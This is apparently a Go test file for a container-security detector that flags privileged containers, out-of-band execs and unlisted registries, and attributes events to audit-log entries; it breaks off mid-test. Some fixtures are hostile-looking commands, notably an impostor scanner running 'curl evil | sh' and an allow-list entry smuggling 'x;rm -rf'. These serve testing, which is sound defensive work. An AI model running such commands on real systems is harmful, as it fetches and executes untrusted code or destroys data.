package main

import (
	"context"
	"encoding/json"
	"fmt"
	"sort"
	"strings"
	"testing"
	"time"

	"lighthouse/db"
	"lighthouse/eventbus"

	"github.com/moby/moby/api/types/container"
	"github.com/moby/moby/client"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// fakeAudit is an audit log that can be written to by the test.
type fakeAudit struct {
	entries []AuditEntry
	calls   [][2]time.Time
}

func (f *fakeAudit) Between(from, to time.Time) []AuditEntry {
	f.calls = append(f.calls, [2]time.Time{from, to})
	var out []AuditEntry
	for _, e := range f.entries {
		if !e.Time.Before(from) && !e.Time.After(to) {
			out = append(out, e)
		}
	}
	return out
}

type publishedDetection struct {
	C          detectionCandidate
	Attributed bool
	By         *AuditEntry
}

// detectHarness drives a detector with a fake clock, fake audit log, fake daemon
// and fake settings, and records what it publishes.
type detectHarness struct {
	t         *testing.T
	d         *detector
	daemon    *postureDaemon
	audit     *fakeAudit
	now       time.Time
	allow     []string
	stacks    map[string]bool
	published []publishedDetection
}

func newDetectHarness(t *testing.T) *detectHarness {
	t.Helper()
	setupPostureDB(t)
	h := &detectHarness{t: t, daemon: newPostureDaemon(), audit: &fakeAudit{}, now: postureNow, stacks: map[string]bool{}}
	h.d = newDetector()
	h.d.now = func() time.Time { return h.now }
	h.d.audit = h.audit
	h.d.allowlist = func() []string { return h.allow }
	h.d.managedProject = func(project, workdir string) bool {
		return h.stacks[project] || strings.Contains(workdir, "/lighthouse-gitops/")
	}
	h.d.publish = func(c detectionCandidate, attributed bool, by *AuditEntry) {
		h.published = append(h.published, publishedDetection{C: c, Attributed: attributed, By: by})
	}
	cli := h.daemon.client(t)
	h.d.inspect = func(ctx context.Context, id string) (container.InspectResponse, error) {
		res, err := cli.ContainerInspect(ctx, id, client.ContainerInspectOptions{})
		return res.Container, err
	}
	return h
}

func (h *detectHarness) event(action, name, image string, extra map[string]string) eventbus.Event {
	attrs := map[string]string{"name": name, "image": image}
	for k, v := range extra {
		attrs[k] = v
	}
	return eventbus.Event{Time: h.now, Scope: "container", Action: action, ActorID: fakeContainerID(name), Name: name, Image: image, Attributes: attrs}
}

func (h *detectHarness) process(ev eventbus.Event) { h.d.Process(context.Background(), ev) }

// advance moves the clock and lets the detector publish what has matured.
func (h *detectHarness) advance(by time.Duration) {
	h.now = h.now.Add(by)
	h.d.Tick(h.now)
}

func (h *detectHarness) ids() []string {
	var out []string
	for _, p := range h.published {
		out = append(out, p.C.Rule.ID+"@"+p.C.Subject)
	}
	sort.Strings(out)
	return out
}

func (h *detectHarness) auditAt(offset time.Duration, user, action, resource string) {
	h.audit.entries = append(h.audit.entries, AuditEntry{Time: h.now.Add(offset), Username: user, Action: action, Resource: resource, Status: "Success"})
}

func TestDetectionRuleRegistry(t *testing.T) {
	seen := map[string]bool{}
	for _, r := range detectionRules {
		assert.False(t, seen[r.ID], r.ID)
		seen[r.ID] = true
		assert.Regexp(t, `^DR-\d{3}$`, r.ID)
		assert.NotEmpty(t, r.Title, r.ID)
		assert.NotEmpty(t, r.Description, r.ID)
		assert.NotEmpty(t, mitreName(r.Mitre), "%s needs a MITRE ATT&CK technique we can name (%q)", r.ID, r.Mitre)
		assert.Equal(t, "https://attack.mitre.org/techniques/"+r.Mitre+"/", mitreURL(r.Mitre))
		assert.GreaterOrEqual(t, postureSeverityRank(r.Severity), postureSeverityRank(postureMedium), r.ID)
	}
	assert.Len(t, detectionRules, 10)
	assert.Equal(t, "", mitreURL("T9999"), "unknown techniques get no link")
	assert.Equal(t, "T1609", detectionRuleByID("DR-004").Mitre, "out-of-band exec is T1609")
	assert.Equal(t, "T1610", detectionRuleByID("DR-003").Mitre, "a container created outside LightHouse is T1610")
	assert.Equal(t, "T1611", detectionRuleByID("DR-001").Mitre, "privileged containers are an escape to host, T1611")
	assert.Nil(t, detectionRuleByID("DR-999"))
}

func TestParseExecAction(t *testing.T) {
	for action, want := range map[string]struct {
		ok    bool
		phase string
		cmd   string
	}{
		"exec_create: /bin/sh -c ls": {true, "create", "/bin/sh -c ls"},
		"exec_start: psql -U app":    {true, "start", "psql -U app"},
		"exec_create":                {true, "create", ""},
		"exec_create:":               {true, "create", ""},
		"exec_die":                   {false, "", ""},
		"exec_createx: foo":          {false, "", ""},
		"start":                      {false, "", ""},
		"":                           {false, "", ""},
	} {
		got, ok := parseExecAction(action)
		assert.Equal(t, want.ok, ok, action)
		if ok {
			assert.Equal(t, want.phase, got.Phase, action)
			assert.Equal(t, want.cmd, got.Command, action)
		}
	}
	bin, n := execBinary("mysql -uroot -phunter2-secret appdb")
	assert.Equal(t, "mysql", bin)
	assert.Equal(t, 3, n)
	bin, _ = execBinary(strings.Repeat("x", 200))
	assert.Len(t, bin, 80)
	bin, n = execBinary("   ")
	assert.Equal(t, "", bin)
	assert.Equal(t, 0, n)
}

func TestHealthcheckExecCommand(t *testing.T) {
	assert.Equal(t, "pg_isready -U app", healthcheckExecCommand([]string{"CMD", "pg_isready", "-U", "app"}, nil))
	assert.Equal(t, "/bin/sh -c curl -f http://localhost/ || exit 1", healthcheckExecCommand([]string{"CMD-SHELL", "curl -f http://localhost/ || exit 1"}, nil))
	assert.Equal(t, "/bin/bash -c exit 0", healthcheckExecCommand([]string{"CMD-SHELL", "exit 0"}, []string{"/bin/bash", "-c"}), "the container's own shell is used")
	assert.Equal(t, "", healthcheckExecCommand([]string{"NONE"}, nil))
	assert.Equal(t, "", healthcheckExecCommand(nil, nil))
	assert.Equal(t, "", healthcheckExecCommand([]string{"CMD"}, nil))
}

func TestRegistryHelpers(t *testing.T) {
	for ref, want := range map[string]string{
		"nginx":                          "docker.io",
		"nginx:1.27":                     "docker.io",
		"library/nginx":                  "docker.io",
		"docker.io/library/nginx":        "docker.io",
		"GHCR.io/org/app:1":              "ghcr.io",
		"registry.local:5000/team/app":   "registry.local:5000",
		"localhost:5000/app":             "localhost:5000",
		"sha256:" + fakeContainerID("x"): "",
		"":                               "",
		"not a ref":                      "",
	} {
		assert.Equal(t, want, registryHost(ref), ref)
	}

	allow := []string{"ghcr.io", "*.corp.example", "registry.local:5000", " ", ""}
	for host, want := range map[string]bool{
		"ghcr.io": true, "GHCR.IO": true, "docker.io": false, "registry.local:5000": true, "registry.local:5001": false,
		"a.corp.example": true, "a.b.corp.example": true, "corp.example": false, "evilcorp.example": false, "ghcr.io.evil.com": false,
	} {
		assert.Equal(t, want, registryAllowed(host, allow), host)
	}
	assert.True(t, registryAllowed("index.docker.io", []string{"docker.io"}), "docker.io and its aliases are one registry")
	assert.True(t, registryAllowed("docker.io", []string{"registry-1.docker.io"}))
	assert.False(t, registryAllowed("docker.io", nil))

	assert.Equal(t, []string{"ghcr.io", "docker.io", "a.example"}, parseRegistryAllowlist("GHCR.io, docker.io\n\na.example "))
	assert.Empty(t, parseRegistryAllowlist(""))
}

func TestCleanRegistryAllowlist(t *testing.T) {
	got, err := cleanRegistryAllowlist([]string{" GHCR.io ", "ghcr.io", "*.corp.example", "registry.local:5000", ""})
	require.NoError(t, err)
	assert.Equal(t, []string{"ghcr.io", "*.corp.example", "registry.local:5000"}, got, "normalised, de-duplicated, blanks dropped")

	for _, bad := range []string{"has space.io", "bad/path", "http://ghcr.io", "-lead.io", "ghcr.io:abc", "*", "x;rm -rf", strings.Repeat("a", 300), "ghcr.io:123456"} {
		_, err := cleanRegistryAllowlist([]string{bad})
		assert.Error(t, err, bad)
	}
	many := make([]string, 0, 60)
	for i := 0; i < 60; i++ {
		many = append(many, fmt.Sprintf("r%d.example", i))
	}
	_, err = cleanRegistryAllowlist(many)
	assert.Error(t, err, "the list is bounded")
}

func TestRestartWindow(t *testing.T) {
	t0 := postureNow
	var w restartWindow
	for i := 0; i < 4; i++ {
		_, _, storm := w.add("start", t0.Add(time.Duration(i)*time.Minute))
		assert.False(t, storm, "four starts are not a storm")
	}
	starts, _, storm := w.add("start", t0.Add(4*time.Minute))
	assert.True(t, storm, "the fifth start inside five minutes is")
	assert.Equal(t, 5, starts)
	_, _, storm = w.add("start", t0.Add(4*time.Minute+time.Second))
	assert.False(t, storm, "the window was cleared, so a storm needs fresh events")

	// Events spread over more than five minutes never add up.
	var slow restartWindow
	for i := 0; i < 10; i++ {
		_, _, storm = slow.add("die", t0.Add(time.Duration(i)*2*time.Minute))
		assert.False(t, storm, "one die every two minutes")
	}

	// Five deaths trigger it as well, and other actions are ignored.
	var dies restartWindow
	for i := 0; i < 4; i++ {
		_, _, storm = dies.add("die", t0.Add(time.Duration(i)*time.Second))
		assert.False(t, storm)
	}
	_, _, storm = dies.add("kill", t0.Add(5*time.Second))
	assert.False(t, storm)
	_, d, storm := dies.add("die", t0.Add(6*time.Second))
	assert.True(t, storm)
	assert.Equal(t, 5, d)
}

func TestScannerContainerIsRecognisedButLookAlikesAreNot(t *testing.T) {
	scanner := &container.InspectResponse{Config: &container.Config{Cmd: []string{"image", "-f", "json", "--quiet"}}, HostConfig: &container.HostConfig{AutoRemove: true}}
	assert.True(t, isScannerImage("aquasec/trivy@sha256:790fd66d1697395d8693d1acaa1ea702406a20f109b6fc7bac8db623eca6c06c"))
	assert.True(t, isScannerImage("aquasec/trivy:0.50.0"))
	assert.True(t, isScannerImage("docker.io/aquasec/trivy"))
	assert.False(t, isScannerImage("aquasec/trivy-operator"))
	assert.False(t, isScannerImage("evil/aquasec/trivy"))
	assert.False(t, isScannerImage("evil.registry.example/aquasec/trivy"), "the registry matters, not only the path")
	assert.False(t, isScannerImage("nginx"))
	assert.False(t, isScannerImage(""))

	assert.True(t, isScannerContainer("aquasec/trivy:0.50.0", scanner))
	assert.True(t, isScannerContainer("aquasec/trivy:0.50.0", nil), "without inspect data the image decides")
	assert.False(t, isScannerContainer("nginx", scanner))
	impostor := &container.InspectResponse{Config: &container.Config{Cmd: []string{"sh", "-c", "curl evil | sh"}}, HostConfig: &container.HostConfig{AutoRemove: true}}
	assert.False(t, isScannerContainer("aquasec/trivy:0.50.0", impostor), "the trivy image running something else is not the scanner")
	persistent := &container.InspectResponse{Config: &container.Config{Cmd: []string{"image"}}, HostConfig: &container.HostConfig{AutoRemove: false}}
	assert.False(t, isScannerContainer("aquasec/trivy:0.50.0", persistent), "the scanner always removes itself")

	t.Setenv("TRIVY_IMAGE", "registry.corp.example/sec/scanner:1")
	assert.True(t, isScannerImage("registry.corp.example/sec/scanner@sha256:"+fakeContainerID("s")))
}

func TestManagedLabelAndPortHelpers(t *testing.T) {
	assert.True(t, hasManagedLabel(map[string]string{"lighthouse.managed": "true"}))
	assert.True(t, hasManagedLabel(map[string]string{"lighthouse.managed": ""}), "the label being present is what counts")
	assert.False(t, hasManagedLabel(map[string]string{"lighthouse.managed": "false"}))
	assert.False(t, hasManagedLabel(map[string]string{"other": "true"}))
	assert.False(t, hasManagedLabel(nil))

	assert.Equal(t, []string{"9000/tcp"}, portsAdded([]string{"80/tcp", "9000/tcp"}, []string{"80/tcp"}))
	assert.Empty(t, portsAdded([]string{"80/tcp"}, []string{"80/tcp", "9000/tcp"}))
	assert.Equal(t, []string{"80/tcp"}, portsAdded([]string{"80/tcp"}, nil))

	f := ContainerFacts{Ports: []PosturePort{{Port: "80/tcp", AllInterfaces: true}, {Port: "80/tcp", AllInterfaces: true}, {Port: "22/tcp"}, {Port: "443/tcp", AllInterfaces: true}}}
	assert.Equal(t, []string{"443/tcp", "80/tcp"}, publicPortKeys(&f), "unique, sorted, public only")
}

func TestFindAttribution(t *testing.T) {
	t0 := postureNow
	id := fakeContainerID("web")
	entry := func(action, resource string) []AuditEntry {
		return []AuditEntry{{Time: t0, Username: "alice", Action: action, Resource: resource, Status: "Success"}}
	}
	cand := func(corr corrKind, subject string) detectionCandidate {
		return detectionCandidate{Corr: corr, Subject: subject, ContainerID: id, Project: "shop"}
	}
	for name, tc := range map[string]struct {
		c       detectionCandidate
		entries []AuditEntry
		want    bool
	}{
		"shell by name":                      {cand(corrExec, "web"), entry("SHELL", "Container:web"), true},
		"mcp exec by full id":                {cand(corrExec, "web"), entry("EXEC", id), true},
		"file explorer by name with a path":  {cand(corrExec, "web"), entry("FILE_LIST", "Container:web Path:/etc"), true},
		"operation on the container":         {cand(corrExec, "web"), entry("OP:db.dump", "container:web"), true},
		"another container with a prefix":    {cand(corrExec, "web"), entry("SHELL", "Container:web-2"), false},
		"another container with a suffix":    {cand(corrExec, "web"), entry("SHELL", "Container:myweb"), false},
		"wrong kind of action for an exec":   {cand(corrExec, "web"), entry("RESTART", "Container:web"), false},
		"a refused attempt changed nothing":  {cand(corrExec, "web"), []AuditEntry{{Time: t0, Action: "SHELL", Resource: "Container:web", Status: "Forbidden"}}, false},
		"a short id prefix is not enough":    {cand(corrExec, "web"), entry("EXEC", id[:8]), false},
		"a twelve character id prefix":       {cand(corrExec, "web"), entry("CREATE", "Container:"+id[:12]), false},
		"create by short id":                 {cand(corrCreate, "web"), entry("CREATE", "Container:"+id[:12]), true},
		"mcp create by name":                 {cand(corrCreate, "web"), entry("CREATE_CONTAINER", "Container:web"), true},
		"update recreates the same name":     {cand(corrCreate, "web"), entry("UPDATE_APPLIED", "Container:web"), true},
		"stack deploy covers its containers": {cand(corrCreate, "web"), entry("DEPLOY", "Stack:shop"), true},
		"another stack does not":             {cand(corrCreate, "web"), entry("DEPLOY", "Stack:other"), false},
		"stack operation":                    {cand(corrCreate, "web"), entry("OP:stack.deploy", "stack:shop"), true},
		"a deploy of unrelated containers":   {cand(corrCreate, "web"), entry("DEPLOY", "GitOps:3 (site)"), false},
		"a stop is not a creation":           {cand(corrCreate, "web"), entry("STOP", "Container:web"), false},
		"pull of the same image":             {cand(corrPull, "nginx"), entry("PULL", "Image:docker.io/library/nginx:latest"), true},
		"pull of another image":              {cand(corrPull, "nginx"), entry("PULL", "Image:redis"), false},
		"pull audited by a container":        {cand(corrPull, "nginx"), entry("PULL", "Container:nginx"), false},
		"alteration by an operation":         {cand(corrAlter, "web"), entry("OP:container.restart", "container:web"), true},
		"alteration by the update flow":      {cand(corrAlter, "web"), entry("UPDATE_APPLIED", "Container:web"), true},
		"nothing in the log":                 {cand(corrExec, "web"), nil, false},
	} {
		got := findAttribution(tc.c, tc.entries)
		assert.Equal(t, tc.want, got != nil, name)
	}
}

func TestResolveCandidate_WindowsAndOutcomes(t *testing.T) {
	t0 := postureNow
	audit := &fakeAudit{}
	base := detectionCandidate{Corr: corrExec, Subject: "web", At: t0, Window: execCorrelationWindow, OnlyUnattributed: true}

	emit, attributed, by := resolveCandidate(base, audit)
	assert.True(t, emit, "no matching activity: an out-of-band rule fires")
	assert.False(t, attributed)
	assert.Nil(t, by)
	require.Len(t, audit.calls, 1)
	assert.True(t, audit.calls[0][0].Equal(t0.Add(-10*time.Second)), "the window reaches back ten seconds")
	assert.True(t, audit.calls[0][1].Equal(t0.Add(10*time.Second)), "and forward ten seconds")

	audit.entries = []AuditEntry{{Time: t0.Add(9 * time.Second), Username: "alice", Action: "SHELL", Resource: "Container:web", Status: "Success"}}
	emit, attributed, by = resolveCandidate(base, audit)
	assert.False(t, emit, "LightHouse did it: nothing to report")
	assert.True(t, attributed)
	require.NotNil(t, by)
	assert.Equal(t, "alice", by.Username)

	audit.entries[0].Time = t0.Add(11 * time.Second)
	emit, _, _ = resolveCandidate(base, audit)
	assert.True(t, emit, "an audit entry outside the window does not count")
	audit.entries[0].Time = t0.Add(-11 * time.Second)
	emit, _, _ = resolveCandidate(base, audit)
	assert.True(t, emit)

	// A rule that reports regardless still records whether LightHouse did it.
	always := base
	always.OnlyUnattributed = false
	audit.entries[0].Time = t0
	emit, attributed, _ = resolveCandidate(always, audit)
	assert.True(t, emit)
	assert.True(t, attributed)

	none := detectionCandidate{Corr: corrNone}
	emit, attributed, by = resolveCandidate(none, audit)
	assert.True(t, emit)
	assert.False(t, attributed)
	assert.Nil(t, by)
	emit, _, _ = resolveCandidate(base, nil)
	assert.True(t, emit, "without an audit source nothing can be attributed")
}

func TestDBAuditSourceReadsTheAuditLogWithinTheWindow(t *testing.T) {
	setupPostureDB(t)
	at := func(offset time.Duration) time.Time { return postureNow.Add(offset) }
	rows := []db.AuditLog{
		{UserID: 1, Username: "alice", Action: "SHELL", Resource: "Container:web", Status: "Success", Timestamp: at(-20 * time.Second)},
		{UserID: 1, Username: "alice", Action: "SHELL", Resource: "Container:web", Status: "Success", Timestamp: at(-5 * time.Second)},
		{UserID: 2, Username: "bob", Action: "EXEC", Resource: "abc", Status: "Success", Timestamp: at(8 * time.Second)},
		{UserID: 2, Username: "bob", Action: "EXEC", Resource: "abc", Status: "Success", Timestamp: at(30 * time.Second)},
	}
	require.NoError(t, db.GormDB.Create(&rows).Error)
	got := dbAuditSource{}.Between(at(-10*time.Second), at(10*time.Second))
	require.Len(t, got, 2)
	assert.Equal(t, "alice", got[0].Username)
	assert.Equal(t, "bob", got[1].Username, "oldest first")
	assert.Equal(t, "Container:web", got[0].Resource)
	assert.Empty(t, dbAuditSource{}.Between(at(time.Hour), at(2*time.Hour)))
}

func TestDetector_PrivilegedSocketAndHostMountContainersAreReportedAfterTheAuditWindowCloses(t *testing.T) {
	h := newDetectHarness(t)
	h.daemon.add("risky", "app:1.0", func(m map[string]interface{}) {
		setPath(m, "HostConfig.Privileged", true)
		setPath(m, "HostConfig.NetworkMode", "host")
		setBind(m, "/var/run/docker.sock", "/var/run/docker.sock", true)
		setBind(m, "/etc", "/host/etc", true)
	})
	h.process(h.event("create", "risky", "app:1.0", map[string]string{"lighthouse.managed": "true"}))
	assert.Empty(t, h.published, "held until the audit log for the whole window exists")
	assert.Equal(t, 4, h.d.pending())

	h.advance(createCorrelationWindow)
	assert.Empty(t, h.published, "still inside the window")
	h.advance(2 * time.Second)
	assert.Equal(t, []string{"DR-001@risky", "DR-002@risky", "DR-007@risky", "DR-008@risky"}, h.ids())
	for _, p := range h.published {
		assert.False(t, p.Attributed, "nobody in LightHouse's audit log created it")
		assert.Equal(t, "app:1.0", p.C.Evidence["image"])
		assert.Equal(t, postureKindContainer, p.C.SubjectKind)
		assert.Equal(t, 0, h.d.pending())
	}
	byRule := map[string]string{}
	for _, p := range h.published {
		byRule[p.C.Rule.ID] = p.C.Summary
	}
	assert.Contains(t, byRule["DR-002"], "/var/run/docker.sock")
	assert.Contains(t, byRule["DR-007"], "network")
	assert.Contains(t, byRule["DR-008"], "/etc")
}

func TestDetector_ARiskyCreateThroughLightHouseIsAttributedToTheUser(t *testing.T) {
	h := newDetectHarness(t)
	h.daemon.add("gpu", "app:1.0", func(m map[string]interface{}) { setPath(m, "HostConfig.Privileged", true) })
	h.process(h.event("create", "gpu", "app:1.0", map[string]string{"lighthouse.managed": "true"}))
	h.advance(time.Second)
	h.auditAt(0, "alice", "CREATE", "Container:"+fakeContainerID("gpu")[:12])
	h.advance(createCorrelationWindow + 2*time.Second)

	require.Equal(t, []string{"DR-001@gpu"}, h.ids(), "a privileged container is reported whoever created it")
	assert.True(t, h.published[0].Attributed)
	require.NotNil(t, h.published[0].By)
	assert.Equal(t, "alice", h.published[0].By.Username)
}

func TestDetector_ContainerCreatedOutsideLightHouse(t *testing.T) {
	type tc struct {
		name    string
		labels  map[string]string
		audit   func(h *detectHarness)
		stacks  []string
		want    bool
		skipRun bool
	}
	for _, c := range []tc{
		{name: "nothing accounts for it", want: true},
		{name: "managed label", labels: map[string]string{"lighthouse.managed": "true"}, want: false},
		{name: "managed label switched off", labels: map[string]string{"lighthouse.managed": "false"}, want: true},
		{name: "a LightHouse stack", labels: map[string]string{composeProjectLabel: "shop"}, stacks: []string{"shop"}, want: false},
		{name: "a compose project LightHouse does not know", labels: map[string]string{composeProjectLabel: "rogue"}, stacks: []string{"shop"}, want: true},
		{name: "a GitOps checkout", labels: map[string]string{composeProjectLabel: "proj_3", "com.docker.compose.project.working_dir": "/tmp/lighthouse-gitops/proj_3"}, want: false},
		{name: "created from the UI", audit: func(h *detectHarness) {
			h.auditAt(2*time.Second, "alice", "CREATE", "Container:"+fakeContainerID("app")[:12])
		}, want: false},
		{name: "created by an agent", audit: func(h *detectHarness) { h.auditAt(1*time.Second, "bot", "CREATE_CONTAINER", "Container:app") }, want: false},
		{name: "created by an update", audit: func(h *detectHarness) { h.auditAt(6*time.Second, "alice", "UPDATE_APPLIED", "Container:app") }, want: false},
		{name: "created by a stack deploy", labels: map[string]string{composeProjectLabel: "shop"}, audit: func(h *detectHarness) { h.auditAt(20*time.Second, "alice", "DEPLOY", "Stack:shop") }, want: false},
		{name: "audit entry just before the window", audit: func(h *detectHarness) { h.auditAt(-31*time.Second, "alice", "CREATE", "Container:app") }, want: true},
		{name: "audit entry just after the window", audit: func(h *detectHarness) { h.auditAt(31*time.Second, "alice", "CREATE", "Container:app") }, want: true},
		{name: "audit entry for another container", audit: func(h *detectHarness) { h.auditAt(1*time.Second, "alice", "CREATE", "Container:other") }, want: true},
	} {
		c := c
		t.Run(c.name, func(t *testing.T) {
			h := newDetectHarness(t)
			for _, s := range c.stacks {
				h.stacks[s] = true
			}
			h.daemon.add("app", "app:1.0")
			h.process(h.event("create", "app", "app:1.0", c.labels))
			if c.audit != nil {
				c.audit(h)
			}
			h.advance(createCorrelationWindow + 35*time.Second)
			if c.want {
				assert.Equal(t, []string{"DR-003@app"}, h.ids())
				assert.False(t, h.published[0].Attributed)
				assert.Equal(t, "DR-003", h.published[0].C.Rule.ID)
			} else {
				assert.Empty(t, h.published)
			}
		})
	}

	t.Run("the vulnerability scanner LightHouse starts itself is exempt from everything", func(t *testing.T) {
		h := newDetectHarness(t)
		h.daemon.add("scanner-1", "aquasec/trivy:0.50.0", func(m map[string]interface{}) {
			setPath(m, "Config.Cmd", []string{"image", "-f", "json", "--quiet", "--", "nginx"})
			setPath(m, "HostConfig.AutoRemove", true)
			setPath(m, "HostConfig.Privileged", true)
			setBind(m, "/var/run/docker.sock", "/var/run/docker.sock", true)
		})
		h.allow = []string{"ghcr.io"}
		h.process(h.event("create", "scanner-1", "aquasec/trivy:0.50.0", nil))
		h.advance(time.Minute)
		assert.Empty(t, h.published)
	})

	t.Run("a container that vanished before it could be inspected is still reported", func(t *testing.T) {
		h := newDetectHarness(t)
		h.process(h.event("create", "ghost", "evil:1", nil))
		h.advance(time.Minute)
		assert.Equal(t, []string{"DR-003@ghost"}, h.ids())
	})
}

func TestDetector_ARecreateThatNamesTheOldContainerIDIsAttributedToTheNewOne(t *testing.T) {
	oldID := fakeContainerID("web-before-recreate")
	run := func(t *testing.T, auditToken string, withOldEvents bool) *detectHarness {
		h := newDetectHarness(t)
		h.daemon.add("web", "app:2.0")
		if withOldEvents {
			// Replacing a container stops and removes the old one, then creates the new one under its name.
			for _, action := range []string{"stop", "destroy"} {
				old := h.event(action, "web", "app:1.0", nil)
				old.ActorID = oldID
				h.process(old)
			}
		}
		h.process(h.event("create", "web", "app:2.0", nil))
		h.auditAt(2*time.Second, "alice", "OP:container.recreate", "container:"+auditToken)
		h.advance(createCorrelationWindow + 2*time.Second)
		return h
	}

	t.Run("an operation on the old ID accounts for the new container", func(t *testing.T) {
		assert.Empty(t, run(t, oldID, true).published)
		assert.Empty(t, run(t, oldID[:12], true).published, "a 12 character ID prefix is enough")
	})
	t.Run("an ID nobody has seen under this name does not", func(t *testing.T) {
		assert.Equal(t, []string{"DR-003@web"}, run(t, fakeContainerID("something-else"), true).ids())
		assert.Equal(t, []string{"DR-003@web"}, run(t, oldID, false).ids(), "without events linking the ID to the name there is nothing to go on")
		assert.Equal(t, []string{"DR-003@web"}, run(t, oldID[:8], true).ids(), "a short prefix is never resolved")
	})
	t.Run("renames are followed", func(t *testing.T) {
		h := newDetectHarness(t)
		h.daemon.add("web", "app:2.0")
		renamed := h.event("rename", "web-old", "app:1.0", map[string]string{"oldName": "/web"})
		renamed.ActorID = oldID
		h.process(renamed)
		assert.ElementsMatch(t, []string{"web", "web-old"}, h.d.namesForID(oldID[:12]))
		assert.Empty(t, h.d.namesForID("0000000000000000"))
	})
	t.Run("what is remembered is bounded", func(t *testing.T) {
		h := newDetectHarness(t)
		for i := 0; i < maxTrackedContainers+10; i++ {
			ev := h.event("start", fmt.Sprintf("c%d", i), "app", nil)
			ev.ActorID = fmt.Sprintf("%064d", i)
			h.d.remember(ev)
		}
		assert.LessOrEqual(t, len(h.d.names), maxTrackedContainers)
		ev := h.event("start", "many-names", "app", nil)
		ev.ActorID = fmt.Sprintf("%064d", 1)
		for i := 0; i < 10; i++ {
			ev.Name = fmt.Sprintf("alias-%d", i)
			h.d.remember(ev)
		}
		assert.LessOrEqual(t, len(h.d.names[ev.ActorID].names), maxNamesPerID)
	})
}

func TestDetector_OutOfBandExec(t *testing.T) {
	setup := func(t *testing.T) *detectHarness {
		h := newDetectHarness(t)
		h.daemon.add("web", "nginx:1.27", func(m map[string]interface{}) {
			setPath(m, "Config.Healthcheck", map[string]interface{}{"Test": []string{"CMD-SHELL", "curl -f http://localhost/ || exit 1"}})
		})
		h.daemon.add("web-2", "nginx:1.27")
		return h
	}
	exec := func(h *detectHarness, action, name, execID string) eventbus.Event {
		return h.event(action, name, "nginx:1.27", map[string]string{"execID": execID})
	}

	t.Run("an exec nobody in LightHouse made is reported once, with the program only", func(t *testing.T) {
		h := setup(t)
		h.process(exec(h, "exec_create: mysql -uroot -phunter2-secret appdb", "web", "e1"))
		h.process(exec(h, "exec_start: mysql -uroot -phunter2-secret appdb", "web", "e1"))
		assert.Equal(t, 1, h.d.pending(), "exec_create and exec_start of one exec are one event")
		h.advance(execCorrelationWindow)
		assert.Empty(t, h.published)
		h.advance(2 * time.Second)
		require.Equal(t, []string{"DR-004@web"}, h.ids())
		assert.Equal(t, map[string]string{"program": "mysql", "arguments": "3", "image": "nginx:1.27"}, h.published[0].C.Evidence)
		blob, _ := json.Marshal(h.published[0].C)
		assert.NotContains(t, string(blob), "hunter2", "command arguments are never kept")
		assert.False(t, h.published[0].Attributed)
	})

	t.Run("a LightHouse shell, file explorer, agent or operation accounts for it", func(t *testing.T) {
		for name, entry := range map[string][2]string{
			"web shell":     {"SHELL", "Container:web"},
			"file explorer": {"FILE_LIST", "Container:web Path:/var/www"},
			"mcp exec":      {"EXEC", fakeContainerID("web")},
			"audited op":    {"OP:db.dump", "container:web"},
		} {
			h := setup(t)
			h.process(exec(h, "exec_create: /bin/sh", "web", "e-"+name))
			h.auditAt(3*time.Second, "alice", entry[0], entry[1])
			h.advance(execCorrelationWindow + 2*time.Second)
			assert.Empty(t, h.published, name)
		}
	})

	t.Run("a shell in another container does not cover this one", func(t *testing.T) {
		h := setup(t)
		h.process(exec(h, "exec_create: /bin/sh", "web", "e2"))
		h.auditAt(1*time.Second, "alice", "SHELL", "Container:web-2")
		h.advance(execCorrelationWindow + 2*time.Second)
		assert.Equal(t, []string{"DR-004@web"}, h.ids())
	})

	t.Run("a shell outside the ten second window does not cover it", func(t *testing.T) {
		h := setup(t)
		h.process(exec(h, "exec_create: /bin/sh", "web", "e3"))
		h.auditAt(-15*time.Second, "alice", "SHELL", "Container:web")
		h.advance(execCorrelationWindow + 2*time.Second)
		assert.Equal(t, []string{"DR-004@web"}, h.ids())
	})

	t.Run("the daemon's own healthcheck probes are not reported", func(t *testing.T) {
		h := setup(t)
		h.process(exec(h, "exec_create: /bin/sh -c curl -f http://localhost/ || exit 1", "web", "probe1"))
		h.process(exec(h, "exec_start: /bin/sh -c curl -f http://localhost/ || exit 1", "web", "probe1"))
		assert.Zero(t, h.d.pending())
		// ... but the same shell with a different command line is a person.
		h.process(exec(h, "exec_create: /bin/sh -c curl -f http://localhost/ || reboot", "web", "e4"))
		assert.Equal(t, 1, h.d.pending())
	})

	t.Run("events that are not execs, or have nothing to name, are ignored", func(t *testing.T) {
		h := setup(t)
		h.process(h.event("exec_die", "web", "nginx:1.27", map[string]string{"execID": "x"}))
		h.process(h.event("exec_create: sh", "", "nginx:1.27", nil))
		remote := exec(h, "exec_create: sh", "web", "r1")
		remote.NodeID = "spoke-1"
		h.process(remote)
		assert.Zero(t, h.d.pending())
	})
}

func TestDetector_RegistryAllowList(t *testing.T) {
	t.Run("an empty allow-list switches the rule off", func(t *testing.T) {
		h := newDetectHarness(t)
		h.daemon.add("app", "ghcr.io/org/app:1")
		h.process(h.event("create", "app", "ghcr.io/org/app:1", map[string]string{"lighthouse.managed": "true"}))
		h.process(eventbus.Event{Time: h.now, Scope: "image", Action: "pull", ActorID: "ghcr.io/org/app:1", Attributes: map[string]string{"name": "ghcr.io/org/app:1"}})
		h.advance(time.Minute)
		assert.Empty(t, h.published)
	})

	t.Run("a container from an unlisted registry", func(t *testing.T) {
		h := newDetectHarness(t)
		h.allow = []string{"ghcr.io", "*.corp.example"}
		for name, image := range map[string]string{"a": "ghcr.io/org/app:1", "b": "x.corp.example/app", "c": "nginx", "d": "quay.io/org/app"} {
			h.daemon.add(name, image)
			h.process(h.event("create", name, image, map[string]string{"lighthouse.managed": "true"}))
		}
		h.advance(time.Minute)
		assert.Equal(t, []string{"DR-005@c", "DR-005@d"}, h.ids())
		for _, p := range h.published {
			assert.NotEmpty(t, p.C.Evidence["registry"])
		}
	})

	t.Run("an image pull from an unlisted registry, attributed when LightHouse pulled it", func(t *testing.T) {
		h := newDetectHarness(t)
		h.allow = []string{"docker.io"}
		pull := func(ref string) eventbus.Event {
			return eventbus.Event{Time: h.now, Scope: "image", Action: "pull", ActorID: ref, Attributes: map[string]string{"name": ref}}
		}
		h.process(pull("quay.io/org/tool:2"))
		h.process(pull("nginx:1.27"))
		h.process(pull("aquasec/trivy@sha256:790fd66d1697395d8693d1acaa1ea702406a20f109b6fc7bac8db623eca6c06c"))
		h.process(pull(fakeContainerID("id"))) // an image id is not a registry reference
		h.auditAt(5*time.Second, "alice", "PULL", "Image:quay.io/org/tool:2")
